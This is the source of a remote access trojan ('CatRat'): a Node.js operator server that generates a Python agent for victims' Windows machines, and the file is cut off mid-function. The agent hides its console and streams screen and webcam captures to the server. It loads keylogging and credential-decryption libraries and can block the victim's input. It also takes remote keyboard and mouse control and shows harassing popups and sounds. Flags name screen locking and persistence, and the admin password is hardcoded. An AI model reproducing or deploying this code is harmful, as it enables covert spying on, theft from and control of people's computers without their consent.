const express = require("express");
const path = require("path");
const fs = require("fs");
const os = require("os");
const { execFile } = require("child_process");

const app = express();
app.use(express.json({ limit: "35mb" }));
app.use(express.static(path.join(__dirname, "public")));

app.get("/", (req, res, next) => {
  const publicHtml = path.join(__dirname, "public", "index.html");
  const rootHtml = path.join(__dirname, "index.html");
  if (fs.existsSync(publicHtml)) return res.sendFile(publicHtml);
  if (fs.existsSync(rootHtml)) return res.sendFile(rootHtml);
  next();
});

const STORE_FILE = path.join(__dirname, "account_devices.json");
const USERS_FILE = path.join(__dirname, "users.json");
const BUILDS_DIR = path.join(__dirname, "builds");
const ONLINE_TTL_MS = 10000;

const accountDevices = new Map();
const pendingCommands = new Map();
const telemetryQueues = new Map();
let usersList = [];

function makeAccountKey(login, password) {
  const l = String(login || "").trim();
  const p = String(password || "");
  if (!l) return "";
  return `${l}::${p}`;
}

function saveUsers() {
  try {
    fs.writeFileSync(USERS_FILE, JSON.stringify(usersList, null, 2), "utf8");
  } catch (e) {}
}

function loadUsers() {
  try {
    if (fs.existsSync(USERS_FILE)) {
      const raw = JSON.parse(fs.readFileSync(USERS_FILE, "utf8"));
      if (Array.isArray(raw)) {
        usersList = raw
          .filter((u) => u && String(u.login || "").trim())
          .map((u) => ({
            login: String(u.login).trim(),
            password: String(u.password || ""),
            banned: Boolean(u.banned),
            banText: String(u.banText || "")
          }));
      }
    }
  } catch (e) {}

  if (!usersList.some((u) => u.login === "admin")) {
    usersList.unshift({
      login: "admin",
      password: "firdavs2014",
      banned: false,
      banText: ""
    });
    saveUsers();
  }
}

function isAdminUser(login, password) {
  return String(login || "") === "admin" && String(password || "") === "firdavs2014";
}

function loadStore() {
  try {
    if (!fs.existsSync(STORE_FILE)) return;
    const raw = JSON.parse(fs.readFileSync(STORE_FILE, "utf8"));
    if (!raw || typeof raw !== "object") return;
    for (const [accKey, list] of Object.entries(raw)) {
      if (!Array.isArray(list)) continue;
      const m = new Map();
      for (const d of list) {
        if (d && d.id) {
          m.set(d.id, {
            id: d.id,
            accountKey: accKey,
            name: d.name || d.id,
            key: d.key || "",
            os: d.os || "Windows",
            lastSeen: 0
          });
        }
      }
      accountDevices.set(accKey, m);
    }
  } catch (e) {}
}

function saveStore() {
  try {
    const out = {};
    for (const [accKey, m] of accountDevices.entries()) {
      out[accKey] = Array.from(m.values()).map((d) => ({
        id: d.id,
        name: d.name,
        key: d.key,
        os: d.os
      }));
    }
    fs.writeFileSync(STORE_FILE, JSON.stringify(out, null, 2), "utf8");
  } catch (e) {}
}

loadUsers();
loadStore();

app.post("/api/auth/login", (req, res) => {
  const { login, password } = req.body || {};
  const u = usersList.find((x) => x.login === String(login || "") && x.password === String(password || ""));
  if (!u) {
    return res.status(401).json({ ok: false, error: "Доступ запрещён: неверные данные." });
  }
  if (u.banned) {
    return res.status(403).json({ ok: false, error: u.banText || "Вы заблокированы" });
  }
  return res.json({ ok: true, user: { login: u.login, password: u.password, banned: u.banned, banText: u.banText } });
});

app.get("/api/admin/users", (req, res) => {
  if (!isAdminUser(req.query.login, req.query.password)) {
    return res.status(403).json({ ok: false, error: "Нет прав" });
  }
  return res.json({ ok: true, users: usersList });
});

app.post("/api/admin/register", (req, res) => {
  const { adminLogin, adminPassword, login, password } = req.body || {};
  if (!isAdminUser(adminLogin, adminPassword)) {
    return res.status(403).json({ ok: false, error: "Нет прав" });
  }
  const cleanLogin = String(login || "").trim();
  const rawPass = String(password || "");
  if (!cleanLogin || !rawPass) {
    return res.status(400).json({ ok: false, error: "Введите логин и пароль" });
  }
  if (usersList.some((x) => x.login === cleanLogin)) {
    return res.status(409).json({ ok: false, error: "Такой логин уже существует" });
  }
  usersList.push({ login: cleanLogin, password: rawPass, banned: false, banText: "" });
  saveUsers();
  return res.json({ ok: true, users: usersList });
});

app.post("/api/admin/edit", (req, res) => {
  const { adminLogin, adminPassword, idx, newLogin, newPassword } = req.body || {};
  if (!isAdminUser(adminLogin, adminPassword)) {
    return res.status(403).json({ ok: false, error: "Нет прав" });
  }
  const i = Number(idx);
  if (!Number.isInteger(i) || i < 0 || i >= usersList.length) {
    return res.status(404).json({ ok: false, error: "Пользователь не найден" });
  }
  const cleanLogin = String(newLogin || "").trim();
  const rawPass = String(newPassword || "");
  if (!cleanLogin || !rawPass) {
    return res.status(400).json({ ok: false, error: "Логин и пароль не могут быть пустыми" });
  }
  if (usersList.some((x, k) => k !== i && x.login === cleanLogin)) {
    return res.status(409).json({ ok: false, error: "Такой логин уже занят" });
  }
  usersList[i].login = cleanLogin;
  usersList[i].password = rawPass;
  saveUsers();
  return res.json({ ok: true, users: usersList });
});

app.post("/api/admin/ban", (req, res) => {
  const { adminLogin, adminPassword, idx, banned, banText } = req.body || {};
  if (!isAdminUser(adminLogin, adminPassword)) {
    return res.status(403).json({ ok: false, error: "Нет прав" });
  }
  const i = Number(idx);
  if (!Number.isInteger(i) || i < 0 || i >= usersList.length) {
    return res.status(404).json({ ok: false, error: "Пользователь не найден" });
  }
  if (usersList[i].login === "admin") {
    return res.status(400).json({ ok: false, error: "Нельзя заблокировать admin" });
  }
  const isBan = Boolean(banned);
  usersList[i].banned = isBan;
  usersList[i].banText = isBan ? (String(banText || "").trim() || "Вы заблокированы") : "";
  saveUsers();
  return res.json({ ok: true, users: usersList });
});

function getAccountMap(accKey) {
  if (!accountDevices.has(accKey)) {
    accountDevices.set(accKey, new Map());
  }
  return accountDevices.get(accKey);
}

function pushCommand(deviceId, action, payload = {}) {
  if (!pendingCommands.has(deviceId)) pendingCommands.set(deviceId, []);
  pendingCommands.get(deviceId).push({ action, payload });
}

function pushTelemetry(accKey, targetId, channel, data) {
  if (!telemetryQueues.has(accKey)) telemetryQueues.set(accKey, []);
  const q = telemetryQueues.get(accKey);
  if (channel === "SCREEN_FRAME" || channel === "WEBCAM_FRAME") {
    for (let i = q.length - 1; i >= 0; i--) {
      if (q[i].targetId === targetId && q[i].channel === channel) {
        q.splice(i, 1);
      }
    }
  }
  q.push({
    id: `${Date.now()}_${Math.random().toString(36).slice(2, 7)}`,
    targetId,
    channel,
    data
  });
  if (q.length > 600) q.splice(0, q.length - 600);
}

app.post("/api/agent/poll", (req, res) => {
  const { login, password, owner, deviceId, name, key, osName } = req.body || {};
  const accKey = makeAccountKey(login || owner, password || "");
  const cleanId = String(deviceId || "").trim();
  if (!accKey || !cleanId) {
    return res.status(400).json({ ok: false, error: "Нет данных аккаунта или deviceId" });
  }

  const m = getAccountMap(accKey);
  const prev = m.get(cleanId);
  m.set(cleanId, {
    id: cleanId,
    accountKey: accKey,
    name: String(name || (prev && prev.name) || cleanId).slice(0, 48),
    key: String(key || (prev && prev.key) || ""),
    os: String(osName || (prev && prev.os) || "Windows"),
    lastSeen: Date.now()
  });
  saveStore();

  const cmds = pendingCommands.get(cleanId) || [];
  pendingCommands.set(cleanId, []);
  res.json({ ok: true, commands: cmds });
});

app.post("/api/agent/telemetry", (req, res) => {
  const { login, password, owner, deviceId, channel, data } = req.body || {};
  const accKey = makeAccountKey(login || owner, password || "");
  const cleanId = String(deviceId || "").trim();
  if (!accKey || !cleanId || !channel) {
    return res.status(400).json({ ok: false });
  }

  const m = getAccountMap(accKey);
  const dev = m.get(cleanId);
  if (dev) dev.lastSeen = Date.now();

  pushTelemetry(accKey, cleanId, channel, data);
  res.json({ ok: true });
});

app.post("/api/agent/offline", (req, res) => {
  const { login, password, owner, deviceId } = req.body || {};
  const accKey = makeAccountKey(login || owner, password || "");
  const cleanId = String(deviceId || "").trim();
  if (accKey && cleanId) {
    const m = getAccountMap(accKey);
    m.delete(cleanId);
    pendingCommands.delete(cleanId);
    saveStore();
  }
  res.json({ ok: true });
});

app.get("/api/account/targets", (req, res) => {
  const accKey = makeAccountKey(req.query.login || req.query.owner, req.query.password || "");
  if (!accKey) return res.json({ targets: [] });

  const now = Date.now();
  const m = getAccountMap(accKey);
  const list = [];
  let changed = false;

  for (const [id, d] of m.entries()) {
    const online = now - (d.lastSeen || 0) <= ONLINE_TTL_MS;
    if (online) {
      list.push({
        id: d.id,
        name: d.name,
        key: d.key,
        os: d.os,
        online: true
      });
    } else if ((d.lastSeen || 0) > 0) {
      m.delete(id);
      pendingCommands.delete(id);
      changed = true;
    }
  }

  if (changed) saveStore();
  res.json({ targets: list });
});

app.post("/api/account/command", (req, res) => {
  const { login, password, owner, targetId, action, payload } = req.body || {};
  const accKey = makeAccountKey(login || owner, password || "");
  if (!accKey || !targetId || !action) {
    return res.status(400).json({ ok: false });
  }

  const m = getAccountMap(accKey);
  const now = Date.now();

  if (targetId === "ALL") {
    for (const [id, d] of m.entries()) {
      if (now - (d.lastSeen || 0) <= ONLINE_TTL_MS) {
        pushCommand(id, action, payload || {});
        if (action === "KILL_RAT") {
          m.delete(id);
        }
      }
    }
    if (action === "KILL_RAT") saveStore();
    return res.json({ ok: true });
  }

  if (!m.has(targetId)) {
    return res.status(404).json({ ok: false, error: "ПК не найден в сессии" });
  }

  pushCommand(targetId, action, payload || {});
  if (action === "KILL_RAT") {
    m.delete(targetId);
    saveStore();
  }

  res.json({ ok: true });
});

app.get("/api/account/telemetry", (req, res) => {
  const accKey = makeAccountKey(req.query.login || req.query.owner, req.query.password || "");
  if (!accKey) return res.json({ items: [] });

  const items = telemetryQueues.get(accKey) || [];
  telemetryQueues.set(accKey, []);
  res.json({ items });
});

function buildAgentScript(ownerLogin, ownerPass, cleanKey, baseUrl) {
  return `import base64
import ctypes
import hashlib
import io
import json
import os
import platform
import shutil
import sqlite3
import string
import subprocess
import sys
import threading
import time
import tkinter as tk
import urllib.request
import uuid
import winreg

try:
    import mss
    from PIL import Image
except Exception:
    mss = None
    Image = None

try:
    import psutil
except Exception:
    psutil = None

try:
    from pynput import keyboard as pynput_kb
except Exception:
    pynput_kb = None

try:
    import win32crypt
except Exception:
    win32crypt = None

try:
    import cv2
except Exception:
    cv2 = None

try:
    import sounddevice as sd
    import numpy as np
except Exception:
    sd = None
    np = None

ACCOUNT_LOGIN = ${JSON.stringify(ownerLogin)}
ACCOUNT_PASSWORD = ${JSON.stringify(ownerPass)}
BUILD_KEY = ${JSON.stringify(cleanKey)}
SERVER_BASE = ${JSON.stringify(baseUrl)}

DEVICE_ID = "PC-" + hashlib.sha256(
    f"{ACCOUNT_LOGIN}:{BUILD_KEY}:{platform.node()}:{uuid.getnode()}".encode("utf-8")
).hexdigest()[:10].upper()

STREAM_ACTIVE = False
STREAM_STOP = threading.Event()
STREAM_MONITOR = 1
STREAM_QUALITY = 50
STREAM_FPS = 6
STREAM_ONE_SHOT = False

CAM_ACTIVE = False
CAM_STOP = threading.Event()
AUDIO_PC_ACTIVE = False
AUDIO_MIC_ACTIVE = False
AUDIO_STOP = threading.Event()
PC_CTRL_ENABLED = False
BLOCK_LOCAL_INPUT = False
KL_ENABLED = False
KL_BUFFER = []
KL_LOCK = threading.Lock()
LOCKER_WIN = None
LOCKER_PASS = ""
LOCKER_ACTIVE = False
IMMORTAL_ACTIVE = False
TASKMGR_LOCKED = False

INPUT_KEYBOARD = 1
KEYEVENTF_KEYUP = 0x0002
KEYEVENTF_UNICODE = 0x0004


class KEYBDINPUT(ctypes.Structure):
    _fields_ = [
        ("wVk", ctypes.c_ushort),
        ("wScan", ctypes.c_ushort),
        ("dwFlags", ctypes.c_ulong),
        ("time", ctypes.c_ulong),
        ("dwExtraInfo", ctypes.POINTER(ctypes.c_ulong)),
    ]


class INPUT_UNION(ctypes.Union):
    _fields_ = [("ki", KEYBDINPUT)]


class INPUT(ctypes.Structure):
    _fields_ = [("type", ctypes.c_ulong), ("u", INPUT_UNION)]


def http_post_json(endpoint_path, payload, timeout=6):
    url = SERVER_BASE + endpoint_path
    body = json.dumps(payload, ensure_ascii=False).encode("utf-8")
    req = urllib.request.Request(
        url,
        data=body,
        headers={"Content-Type": "application/json"},
        method="POST"
    )
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        raw = resp.read().decode("utf-8", errors="replace")
        return json.loads(raw) if raw else {}


def clamp_count(val):
    try:
        n = int(val)
    except Exception:
        n = 1
    return max(1, min(100, n))


def trigger_popup_alert(kind="error", title="Ошибка", text="", count=1):
    rep = clamp_count(count)
    kind_map = {"error": 0x10, "warning": 0x30, "info": 0x40}
    flags = kind_map.get(str(kind or "error").lower(), 0x10) | 0x00040000
    safe_title = str(title or "System")
    safe_text = str(text or "")

    def _worker():
        for _ in range(rep):
            try:
                ctypes.windll.user32.MessageBoxW(0, safe_text, safe_title, flags)
            except Exception:
                pass
            if rep > 1:
                time.sleep(0.15)
        send_telem("LOG", f"Показано окон ({kind}): {rep}")

    threading.Thread(target=_worker, daemon=True).start()


def speak_text_loop(text="", count=1):
    rep = clamp_count(count)
    raw = str(text or "").replace("'", "''")
    if not raw.strip():
        return

    def _worker():
        ps = (
            "Add-Type -AssemblyName System.Speech; "
            "$s = New-Object System.Speech.Synthesis.SpeechSynthesizer; "
            f"for ($i = 0; $i -lt {rep}; $i++) {{ $s.Speak('{raw}') }}"
        )
        try:
            run_ps(ps, timeout=max(20, rep * 8))
            send_telem("LOG", f"Озвучка выполнена: {rep} раз(а)")
        except Exception as e:
            send_telem("LOG", f"Ошибка озвучки: {e}")

    threading.Thread(target=_worker, daemon=True).start()


def play_system_sound_loop(sound="error", count=1):
    rep = clamp_count(count)
    sound_map = {
        "error": "Hand",
        "question": "Question",
        "warning": "Exclamation",
        "info": "Asterisk",
        "asterisk": "Asterisk",
    }
    sys_sound = sound_map.get(str(sound or "error").lower(), "Hand")

    def _worker():
        ps = (
            f"for ($i = 0; $i -lt {rep}; $i++) {{ "
            f"[System.Media.SystemSounds]::{sys_sound}.Play(); "
            "Start-Sleep -Milliseconds 350 }"
        )
        try:
            run_ps(ps, timeout=max(20, rep * 2 + 10))
            send_telem("LOG", f"Звук ({sound}) воспроизведён: {rep} раз(а)")
        except Exception as e:
            send_telem("LOG", f"Ошибка звука: {e}")

    threading.Thread(target=_worker, daemon=True).start()


def set_wallpaper_from_b64(file_name="", b64_content=""):
    def _worker():
        try:
            if not b64_content:
                send_telem("LOG", "Обои: выберите картинку перед отправкой.")
                return
            safe_name = os.path.basename(file_name or "wallpaper.jpg")
            ext = os.path.splitext(safe_name)[1].lower()
            if ext not in (".jpg", ".jpeg", ".png", ".bmp"):
                ext = ".jpg"
            wall_dir = os.path.join(os.environ.get("TEMP", r"C:\\Temp"), "CatRatMedia")
            os.makedirs(wall_dir, exist_ok=True)
            img_path = os.path.join(wall_dir, f"wall_{int(time.time())}{ext}")
            raw_bytes = base64.b64decode(b64_content)

            if Image is not None:
                im = Image.open(io.BytesIO(raw_bytes))
                if im.mode in ("RGBA", "P", "LA"):
                    im = im.convert("RGB")
                bmp_path = os.path.splitext(img_path)[0] + ".bmp"
                im.save(bmp_path, format="BMP")
                target_path = os.path.abspath(bmp_path)
            else:
                with open(img_path, "wb") as f:
                    f.write(raw_bytes)
                target_path = os.path.abspath(img_path)

            try:
                with winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Control Panel\\Desktop", 0, winreg.KEY_SET_VALUE) as k:
                    winreg.SetValueEx(k, "Wallpaper", 0, winreg.REG_SZ, target_path)
                    winreg.SetValueEx(k, "WallpaperStyle", 0, winreg.REG_SZ, "10")
                    winreg.SetValueEx(k, "TileWallpaper", 0, winreg.REG_SZ, "0")
            except Exception:
                pass

            SPI_SETDESKWALLPAPER = 0x0014
            SPIF_UPDATEINIFILE = 0x01
            SPIF_SENDCHANGE = 0x02

            user32 = ctypes.windll.user32
            user32.SystemParametersInfoW.argtypes = [
                ctypes.c_uint,
                ctypes.c_uint,
                ctypes.c_wchar_p,
                ctypes.c_uint,
            ]
            user32.SystemParametersInfoW.restype = ctypes.c_int

            ok = user32.SystemParametersInfoW(
                SPI_SETDESKWALLPAPER,
                0,
                target_path,
                SPIF_UPDATEINIFILE | SPIF_SENDCHANGE
            )
            if ok:
                send_telem("LOG", f"Обои рабочего стола установлены: {safe_name}")
            else:
                run_ps(
                    "RUNDLL32.EXE user32.dll,UpdatePerUserSystemParameters 1, True",
                    timeout=15
                )
                send_telem("LOG", f"Обои обновлены через систему: {safe_name}")
        except Exception as e:
            send_telem("LOG", f"Ошибка установки обоев: {e}")

    threading.Thread(target=_worker, daemon=True).start()


def _extract_wav_from_video(video_path, out_wav_path):
    ffmpeg_bin = shutil.which("ffmpeg")
    if ffmpeg_bin:
        p = subprocess.run(
            [ffmpeg_bin, "-y", "-i", video_path, "-vn", "-acodec", "pcm_s16le", "-ar", "44100", "-ac", "2", out_wav_path],
            capture_output=True,
            timeout=60,
            creationflags=subprocess.CREATE_NO_WINDOW if os.name == "nt" else 0
        )
        if p.returncode == 0 and os.path.exists(out_wav_path) and os.path.getsize(out_wav_path) > 100:
            return True

    try:
        from moviepy.editor import VideoFileClip
        clip = VideoFileClip(video_path)
        if clip.audio is not None:
            clip.audio.write_audiofile(out_wav_path, fps=44100, nbytes=2, codec="pcm_s16le", logger=None)
            clip.close()
            if os.path.exists(out_wav_path) and os.path.getsize(out_wav_path) > 100:
                return True
    except Exception:
        pass

    return False


def play_video_audio_from_b64(file_name="", b64_content="", count=1):
    rep = clamp_count(count)

    def _worker():
        tmp_dir = os.path.join(os.environ.get("TEMP", r"C:\\Temp"), "CatRatMedia")
        os.makedirs(tmp_dir, exist_ok=True)
        safe_name = os.path.basename(file_name or "media.mp4")
        ext = os.path.splitext(safe_name)[1].lower() or ".mp4"
        vid_path = os.path.join(tmp_dir, f"vid_{int(time.time())}{ext}")
        wav_path = os.path.join(tmp_dir, f"aud_{int(time.time())}.wav")

        try:
            if not b64_content:
                send_telem("LOG", "Звук из видео/MP4: выберите файл перед отправкой.")
                return

            with open(vid_path, "wb") as f:
                f.write(base64.b64decode(b64_content))

            has_wav = _extract_wav_from_video(vid_path, wav_path)

            if has_wav:
                safe_wav = wav_path.replace("'", "''")
                ps_wav = (
                    "$sp = New-Object System.Media.SoundPlayer('" + safe_wav + "'); "
                    "$sp.Load(); "
                    f"for ($i = 0; $i -lt {rep}; $i++) {{ $sp.PlaySync() }}"
                )
                run_ps(ps_wav, timeout=max(30, rep * 45))
                send_telem("LOG", f"Звук из видео «{safe_name}» воспроизведён {rep} раз(а).")
                return

            safe_vid = vid_path.replace("'", "''")
            ps_media = (
                "Add-Type -AssemblyName PresentationCore; "
                "$mp = New-Object System.Windows.Media.MediaPlayer; "
                "$mp.Volume = 1.0; "
                f"for ($i = 0; $i -lt {rep}; $i++) {{ "
                f"  $mp.Open([Uri]::new('{safe_vid}')); "
                "  $deadline = (Get-Date).AddSeconds(20); "
                "  while (-not $mp.NaturalDuration.HasTimeSpan -and (Get-Date) -lt $deadline) { Start-Sleep -Milliseconds 100 } "
                "  $mp.Position = [TimeSpan]::Zero; "
                "  $mp.Play(); "
                "  $durMs = if ($mp.NaturalDuration.HasTimeSpan) { [int][Math]::Ceiling($mp.NaturalDuration.TimeSpan.TotalMilliseconds) } else { 4000 }; "
                "  Start-Sleep -Milliseconds ([Math]::Min([Math]::Max($durMs, 500), 120000)); "
                "  $mp.Stop() "
                "} "
                "$mp.Close()"
            )
            run_ps(ps_media, timeout=max(30, rep * 45))
            send_telem("LOG", f"Звук из «{safe_name}» воспроизведён {rep} раз(а).")
        except Exception as e:
            send_telem("LOG", f"Ошибка воспроизведения звука из видео: {e}")
        finally:
            for p_tmp in (vid_path, wav_path):
                try:
                    if os.path.exists(p_tmp):
                        os.remove(p_tmp)
                except Exception:
                    pass

    threading.Thread(target=_worker, daemon=True).start()


def _volume_ps_script(mode="get", level=50, mute_val=None):
    lvl = max(0, min(100, int(level)))
    mute_arg = "$null" if mute_val is None else ("$true" if bool(mute_val) else "$false")
    return f"""
$mode = "{mode}"
$targetLvl = {lvl}
$targetMute = {mute_arg}

$cs = @'
using System;
using System.Runtime.InteropServices;

[Guid("5CDF2C82-841E-4546-9722-0CF74078229A"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
interface IAudioEndpointVolume {{
  int _0(); int _1(); int _2(); int _3();
  int SetMasterVolumeLevelScalar(float fLevel, Guid pguidEventContext);
  int _5();
  int GetMasterVolumeLevelScalar(out float pfLevel);
  int _7(); int _8(); int _9(); int _10();
  int SetMute([MarshalAs(UnmanagedType.Bool)] bool bMute, Guid pguidEventContext);
  int GetMute([MarshalAs(UnmanagedType.Bool)] out bool pbMute);
}}

[Guid("D666063F-1587-4E43-81F1-B948E807363F"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
interface IMMDevice {{
  int Activate(ref Guid iid, int dwClsCtx, IntPtr pActivationParams, [MarshalAs(UnmanagedType.IUnknown)] out object ppInterface);
}}

[Guid("A95664D2-9614-4F35-A746-DE8DB63617E6"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
interface IMMDeviceEnumerator {{
  int GetDefaultAudioEndpoint(int dataFlow, int role, out IMMDevice ppDevice);
}}

[ComImport, Guid("BCDE0395-E52F-467C-8E3D-C4579291692E")]
class MMDeviceEnumeratorComObject {{}}

public class AudioCtl {{
  public static IAudioEndpointVolume GetVol() {{
    var en = (IMMDeviceEnumerator)(new MMDeviceEnumeratorComObject());
    IMMDevice dev;
    Marshal.ThrowExceptionForHR(en.GetDefaultAudioEndpoint(0, 1, out dev));
    Guid iid = typeof(IAudioEndpointVolume).GUID;
    object obj;
    Marshal.ThrowExceptionForHR(dev.Activate(ref iid, 23, IntPtr.Zero, out obj));
    return (IAudioEndpointVolume)obj;
  }}
}}
'@

try {{
  Add-Type -TypeDefinition $cs -ErrorAction Stop
  $vol = [AudioCtl]::GetVol()
  if ($mode -eq "set") {{
    [void]$vol.SetMasterVolumeLevelScalar([float]($targetLvl / 100.0), [Guid]::Empty)
    if ($null -ne $targetMute) {{
      [void]$vol.SetMute([bool]$targetMute, [Guid]::Empty)
    }}
  }} elseif ($mode -eq "mute") {{
    [void]$vol.SetMute([bool]$targetMute, [Guid]::Empty)
  }}
  $curScalar = 0.0
  [void]$vol.GetMasterVolumeLevelScalar([ref]$curScalar)
  $curMute = $false
  [void]$vol.GetMute([ref]$curMute)
  $pct = [int][Math]::Round($curScalar * 100.0)
  Write-Output ("VOL:" + $pct + "|MUTE:" + ($(if ($curMute) {{ "1" }} else {{ "0" }})))
}} catch {{
  $wsh = New-Object -ComObject WScript.Shell
  if ($mode -eq "mute") {{
    $wsh.SendKeys([char]173)
  }} elseif ($mode -eq "set") {{
    for ($i = 0; $i -lt 50; $i++) {{ $wsh.SendKeys([char]174); Start-Sleep -Milliseconds 10 }}
    $steps = [int][Math]::Round($targetLvl / 2.0)
    for ($j = 0; $j -lt $steps; $j++) {{ $wsh.SendKeys([char]175); Start-Sleep -Milliseconds 10 }}
  }}
  Write-Output ("VOL:" + $targetLvl + "|MUTE:" + ($(if ($targetMute -eq $true) {{ "1" }} else {{ "0" }})))
}}
"""


def set_pc_volume(level=50, mute=None):
    def _worker():
        try:
            mode = "mute" if (mute is not None and level is None) else "set"
            out = run_ps(_volume_ps_script(mode=mode, level=level or 0, mute_val=mute), timeout=20)
            send_telem("VOLUME_STATE", out or f"VOL:{clamp_count(level)}|MUTE:0")
            send_telem("LOG", f"Громкость на ПК обновлена ({out or level}).")
        except Exception as e:
            send_telem("LOG", f"Ошибка управления громкостью: {e}")

    threading.Thread(target=_worker, daemon=True).start()


def get_pc_volume():
    def _worker():
        try:
            out = run_ps(_volume_ps_script(mode="get"), timeout=15)
            send_telem("VOLUME_STATE", out or "VOL:50|MUTE:0")
        except Exception as e:
            send_telem("LOG", f"Ошибка чтения громкости: {e}")

    threading.Thread(target=_worker, daemon=True).start()


def send_telem(channel, data):
    try:
        http_post_json("/api/agent/telemetry", {
            "login": ACCOUNT_LOGIN,
            "password": ACCOUNT_PASSWORD,
            "deviceId": DEVICE_ID,
            "channel": channel,
            "data": data
        }, timeout=5)
    except Exception:
        pass


def send_unicode_char(ch):
    try:
        code = ord(ch)
        if code == 10:
            press_key_payload({"key": "Enter", "code": "Enter"})
            return
        if code == 13:
            return
        down = INPUT()
        down.type = INPUT_KEYBOARD
        down.u.ki = KEYBDINPUT(0, code, KEYEVENTF_UNICODE, 0, None)

        up = INPUT()
        up.type = INPUT_KEYBOARD
        up.u.ki = KEYBDINPUT(0, code, KEYEVENTF_UNICODE | KEYEVENTF_KEYUP, 0, None)

        arr = (INPUT * 2)(down, up)
        ctypes.windll.user32.SendInput(2, arr, ctypes.sizeof(INPUT))
    except Exception:
        pass


def hide_console_window():
    try:
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd:
            ctypes.windll.user32.ShowWindow(hwnd, 0)
    except Exception:
        pass


def move_mouse_norm(nx, ny):
    try:
        sw = ctypes.windll.user32.GetSystemMetrics(0)
        sh = ctypes.windll.user32.GetSystemMetrics(1)
        x = max(0, min(sw - 1, int(float(nx) * sw)))
        y = max(0, min(sh - 1, int(float(ny) * sh)))
        ctypes.windll.user32.SetCursorPos(x, y)
    except Exception:
        pass


def click_mouse_norm(nx=None, ny=None, button="left"):
    try:
        if nx is not None and ny is not None:
            move_mouse_norm(nx, ny)
        if button == "right":
            ctypes.windll.user32.mouse_event(0x0008, 0, 0, 0, 0)
            time.sleep(0.02)
            ctypes.windll.user32.mouse_event(0x0010, 0, 0, 0, 0)
        else:
            ctypes.windll.user32.mouse_event(0x0002, 0, 0, 0, 0)
            time.sleep(0.02)
            ctypes.windll.user32.mouse_event(0x0004, 0, 0, 0, 0)
    except Exception:
        pass


def scroll_mouse_delta(delta_y):
    try:
        val = int(delta_y or 0)
        if val != 0:
            ctypes.windll.user32.mouse_event(0x0800, 0, 0, val, 0)
    except Exception:
        pass


def set_local_input_blocked(blocked):
    global BLOCK_LOCAL_INPUT
    BLOCK_LOCAL_INPUT = bool(blocked)
    try:
        ctypes.windll.user32.BlockInput(1 if BLOCK_LOCAL_INPUT else 0)
    except Exception:
        pass


VK_MAP = {
    "Enter": 0x0D,
    "Escape": 0x1B,
    "Esc": 0x1B,
    "Backspace": 0x08,
    " ": 0x20,
    "Space": 0x20,
    "Tab": 0x09,
    "F4": 0x73,
    "Delete": 0x2E,
    "ArrowUp": 0x26,
    "ArrowDown": 0x28,
    "ArrowLeft": 0x25,
    "ArrowRight": 0x27,
}


def press_key_payload(payload):
    try:
        key = str((payload or {}).get("key") or "")
        code = str((payload or {}).get("code") or "")
        alt = bool((payload or {}).get("alt"))
        ctrl = bool((payload or {}).get("ctrl"))

        vk = VK_MAP.get(key) or VK_MAP.get(code)
        if not vk and len(key) == 1:
            vk = ctypes.windll.user32.VkKeyScanW(ord(key)) & 0xFF

        if alt:
            ctypes.windll.user32.keybd_event(0x12, 0, 0, 0)
        if ctrl:
            ctypes.windll.user32.keybd_event(0x11, 0, 0, 0)

        if vk:
            ctypes.windll.user32.keybd_event(vk, 0, 0, 0)
            time.sleep(0.02)
            ctypes.windll.user32.keybd_event(vk, 0, KEYEVENTF_KEYUP, 0)

        if ctrl:
            ctypes.windll.user32.keybd_event(0x11, 0, KEYEVENTF_KEYUP, 0)
        if alt:
            ctypes.windll.user32.keybd_event(0x12, 0, KEYEVENTF_KEYUP, 0)
    except Exception:
        pass


def type_text_payload(text):
    try:
        s = str(text or "")
        for ch in s:
            send_unicode_char(ch)
            time.sleep(0.01)
    except Exception:
        pass


def capture_single_frame(sct, mon_idx, quality, channel="SCREEN_FRAME"):
    idx = max(1, min(len(sct.monitors) - 1, int(mon_idx or 1))) if len(sct.monitors) > 1 else 0
    mon = sct.monitors[idx]
    shot = sct.grab(mon)
    img = Image.frombytes("RGB", shot.size, shot.bgra, "raw", "BGRX")
    img.thumbnail((1024, 576))
    buf = io.BytesIO()
    q = max(20, min(90, int(quality or 50)))
    img.save(buf, format="JPEG", quality=q, optimize=True)
    b64_jpg = base64.b64encode(buf.getvalue()).decode("ascii")
    send_telem(channel, "data:image/jpeg;base64," + b64_jpg)


def screen_stream_loop():
    global STREAM_ONE_SHOT
    if not mss or not Image:
        return
    with mss.mss() as sct:
        while not STREAM_STOP.is_set():
            if STREAM_ONE_SHOT:
                STREAM_ONE_SHOT = False
                try:
                    capture_single_frame(sct, STREAM_MONITOR, max(60, STREAM_QUALITY), "SNAPSHOT_FRAME")
                except Exception:
                    pass
            if not STREAM_ACTIVE:
                time.sleep(0.2)
                continue
            try:
                capture_single_frame(sct, STREAM_MONITOR, STREAM_QUALITY, "SCREEN_FRAME")
            except Exception:
                pass
            fps = max(1, min(15, int(STREAM_FPS or 6)))
            time.sleep(1.0 / fps)


def open_camera_device():
    for idx in (0, 1, 2):
        for backend in (getattr(cv2, "CAP_DSHOW", 0), 0):
            try:
                cap = cv2.VideoCapture(idx, backend) if backend else cv2.VideoCapture(idx)
                if cap and cap.isOpened():
                    ok, frame = cap.read()
                    if ok and frame is not None:
                        return cap
                if cap:
                    cap.release()
            except Exception:
                pass
    return None


def webcam_stream_loop():
    global CAM_ACTIVE
    cap = None
    fail_notified = False
    while not CAM_STOP.is_set():
        if not CAM_ACTIVE:
            fail_notified = False
            if cap is not None:
                try:
                    cap.release()
                except Exception:
                    pass
                cap = None
            time.sleep(0.2)
            continue

        if cv2 is None or Image is None:
            if not fail_notified:
                send_telem("LOG", "Вебкамера: установите opencv-python и Pillow на ПК агента.")
                fail_notified = True
            CAM_ACTIVE = False
            continue

        if cap is None:
            cap = open_camera_device()
            if cap is None:
                if not fail_notified:
                    send_telem("LOG", "Вебкамера на ПК не найдена или занята другим приложением.")
                    fail_notified = True
                CAM_ACTIVE = False
                continue

        try:
            ok, frame = cap.read()
            if not ok or frame is None:
                time.sleep(0.15)
                continue
            rgb = cv2.cvtColor(frame, cv2.COLOR_BGR2RGB)
            img = Image.fromarray(rgb)
            img.thumbnail((640, 480))
